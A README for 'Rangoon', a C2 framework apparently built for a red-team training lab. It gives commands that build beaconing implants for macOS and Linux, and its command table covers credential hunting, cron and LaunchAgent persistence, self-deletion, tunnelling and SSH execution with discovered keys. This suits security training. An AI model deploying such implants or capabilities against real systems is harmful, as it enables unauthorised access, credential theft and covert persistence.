# Rangoon

A learning-purpose C2 framework for Unix systems (macOS, Linux) — inspired by
Cobalt Strike's UX model and SpecterOps' Poseidon (the "Cobalt Strike for Unix"
implant). Built for the RTO II course private lab.

## Current state (v0.1)

- **Server** (`rangoon-server`): HTTPS listener with self-signed TLS, session
  registry, per-session task queues, interactive operator console
- **Implant** (`rangoon-implant`): dependency-free Go agent, PSK-authenticated
  X25519 ECDH handshake → per-session AES-256-GCM encryption, server-controlled
  sleep with jitter
- **Payload generator**: `generate` console command cross-compiles the implant
  with PSK/URL/sleep/jitter baked in via `-ldflags -X`
- **Operator API + client**: authenticated loopback HTTPS JSON API and
  standalone `rangoon-client` / `rangoon-tui`, while preserving the embedded
  console
- **Operator state**: persisted session history, notes, tags, task export, and
  JSONL audit events
- Tested end-to-end on macOS (server + implant on the same host)

## Quickstart

For setup, platform-specific generation, VM networking, normal session use,
daemon/client mode, and troubleshooting, see the [usage guide](docs/USAGE.md).
For API details, see [operator API docs](docs/OPERATOR_API.md). For transport
implementation details, see [transport methods](docs/TRANSPORTS.md). For the
signed external-module foundation and built-in benign modules, see [module
docs](docs/MODULES.md). For sandboxed WASI modules, see
[WASM modules](docs/WASM_MODULES.md). For the current macOS-focused command inventory, see
[macOS inventory](docs/MACOS_INVENTORY.md). For the Mach-O memory loader
engineering notes (bug fixes for object/exec/dylib loading), see
[Mach-O loader notes](docs/MACHO_LOADER_NOTES.md). For writing BOF-style
object files, see the [BOF SDK](bof/README.md). For the desktop operator client,
see [desktop UI](docs/UI.md).

```
# start the team server (run from the repo root)
go run ./cmd/rangoon-server
# first run prints the PSK and writes it to server-state/psk

# build an implant for this machine
generate

# or for another platform
generate --os=linux --arch=amd64 --sleep=30 --jitter=0.3 --url=https://your-server:8443
# -> out/rangoon-<os>-<arch>

```

Payload output format:

- macOS targets produce Mach-O executables.
- Linux targets produce ELF executables.
- Raw shellcode is not produced by the current generator.

For a lab VM on another host, the listener must bind an address the VM can
reach. The default `127.0.0.1:8443` is intentionally local-only.

```
go run ./cmd/rangoon-server -addr 0.0.0.0:8443
curl -k https://<server-lan-ip>:8443/health
generate --os=linux --arch=arm64 --url=https://<server-lan-ip>:8443
```

Headless server with password-based operator login:

```
go run ./cmd/rangoon-server -api-addr 0.0.0.0:9443 -no-console -no-listener -operator-password='change-this-long-password' -tls-hosts localhost,127.0.0.1,192.168.0.204 -rotate-tls
go run ./cmd/rangoon-client -url https://192.168.0.204:9443 -ca server.crt -password='change-this-long-password' -name client-a
```

`-no-listener` skips the default listener only. Saved listeners are restored on
startup unless you also pass `-no-restore-listeners`.

Then create a listener and generate from it:

```
rangoon> listener add lab-linux --type=https-beacon --bind=0.0.0.0:8443 --url=https://192.168.0.204:8443
rangoon> generate --listener=lab-linux --os=linux --arch=arm64 --sleep=30 --jitter=0.3
```

Terminal UI client:

```
go run ./cmd/rangoon-tui -url https://192.168.0.204:9443 -ca server.crt -password='change-this-long-password' -name client-a
```

Run the implant on a target (your lab VM); a session appears:

```
rangoon> sessions
 #    SESSION            HOST             USER        OS/ARCH      PID
 1    ee0ff08d063b4a84   lab-box          labuser     linux/amd64  1234

rangoon> interact 1
agent(ee0ff08d063b4a84)> pwd
queued t1 (pwd)
[ee0ff08d063b4a84] task t1:
/home/labuser
```

## Console commands

| Command | What it does |
|---|---|
| `sessions` | list connected implants |
| `clients` | list active/recent operator API clients |
| `listeners` | list beacon listeners |
| `listener add/stop` | start or stop a named beacon listener; supports `https-beacon`, `https-mtls-beacon`, `websocket-tls`, `quic`, and `tcp-beacon` |
| `interact <id\|index>` | select a session |
| `tasks` | task history with state (queued/running/completed/failed) |
| `jobs` | queued/running jobs across all sessions |
| `socks [port]` / `socks stop` | SOCKS5 proxy tunneled through the session |
| `rportfwd <port> <host> <dport>` / `rportfwd stop <port>` | bind port on target, forward via server to dest |
| `link_tcp <port>` / `link_tcp stop <port>` | start or stop a parent-agent TCP link listener for child `tcp-beacon` payloads |
| `sshexec <host[:port]> <user> <key-path> <cmd...>` | run a command over SSH with a discovered private key |
| `autorun <task...>` | tasks auto-enqueued on every new session |
| `defenses` | enumerate security tooling watching the target |
| `info` | re-query agent metadata |
| `exec <prog> [args...]` | run a program directly (no shell) |
| `shell <cmdline>` | run via `/bin/sh -c` |
| `wasm <file.wasm> [args...]` | run a sandboxed WASI module; the UI can also load JSON command manifests from `wasm_script/` |
| `ps` | process list |
| `env` / `pwd` | environment variables / working directory |
| `ls [path]` | directory listing |
| `find <path> [glob]` | search files by name pattern |
| `netstat` | network connections |
| `portscan <host> <ports...>` | TCP connect scan (`22,80 443 1000-1100`) |
| `creds` | hunt Unix credentials (SSH keys, Kerberos ccache, AWS, kube) |
| `screenshot` | capture screen (macOS) → `downloads/` |
| `read <path>` | read remote file (base64) |
| `write <remote> <b64>` | write remote file |
| `download <remote>` | queue chunked server-side file download; sync from UI downloads view |
| `upload <local> [remote]` | stage local file on the server, then upload to agent in chunks; defaults to the Beacon cwd using the local filename |
| `get <url> <remote-path>` | agent downloads a URL to disk |
| `persist [name] [remove]` | install/remove persistence (LaunchAgent on macOS, `@reboot` cron on Linux) |
| `selfdelete` | delete the agent binary from disk |
| `rm <path>` | delete remote file/dir |
| `sleep <sec> [jitter]` | change beacon interval |
| `rspawnto [show] / check <path> [args...] / set <path> [args...] / reset` | safe spawn-target setting/check; does not spawn |
| `rspawn [start] / status / stop` | start, inspect, or stop the configured process |
| `kill` | task the implant to exit |
| `generate [--os=O --arch=A --sleep=S --jitter=J --url=U --out=DIR]` | build an agent |
| `psk` | show the server PSK |

## Architecture

```
cmd/rangoon-server ──► internal/operatorlocal ──► internal/server ──► internal/protocol
        │                         ▲                         ▲                ▲
        ├─► internal/operatorhttp ─┘                         │                │
        └─► internal/console                                 │                │
cmd/rangoon-client ──► internal/operatorclient ──────────────┘                │
cmd/rangoon-tui ─────► internal/tui ─► internal/operatorclient ───────────────┤
cmd/rangoon-implant ──► internal/implant ────────────────────────────────────┘
```

- **Protocol** (`internal/protocol`): the wire contract. The same outer JSON
  envelope is carried over HTTPS, mTLS HTTPS, WebSocket TLS, or QUIC; after the
  handshake everything is AES-256-GCM encrypted. HTTP-based agents default to
  `/api/v1/agent/checkin` and keep legacy `/beacon` compatibility.
- **Session crypto**: implant and server each generate ephemeral X25519
  keypairs; the session key is `HKDF-SHA256(ecdhShared || PSK, salt || pubKeys)`.
  The PSK makes the handshake MITM-resistant and is baked into generated
  payloads (rotate by deleting `server-state/psk` and regenerating).
- **Operator API** (`internal/operatorapi`): transport-neutral session, task,
  health, result, audit, and export models shared by embedded and remote
  clients.
- **Server console** lives in `internal/console` and talks through its explicit
  `OperatorService` boundary. The embedded console uses `internal/operatorlocal`;
  the standalone client uses `internal/operatorclient` over HTTPS JSON.
- **Operator state** (`internal/operatorstore`): persisted session/task records,
  notes, tags, exports, and audit JSONL under the server state directory.

## Lab notes and limits (v0.1)

- TLS cert verification is skipped in the implant (self-signed lab cert) —
  cert pinning is on the roadmap
- Agent metadata is sent encrypted (after the handshake), but the handshake
  envelopes themselves are plaintext JSON — profiling/cover traffic is future
  work
- Tasks/results batch per beacon; large files base64 in one task (8 MiB cap) —
  chunking is future work
- No OPSEC features yet (that's deliberate: architecture first, evasion later)

See `PROJECT_NOTES.md` for the roadmap.
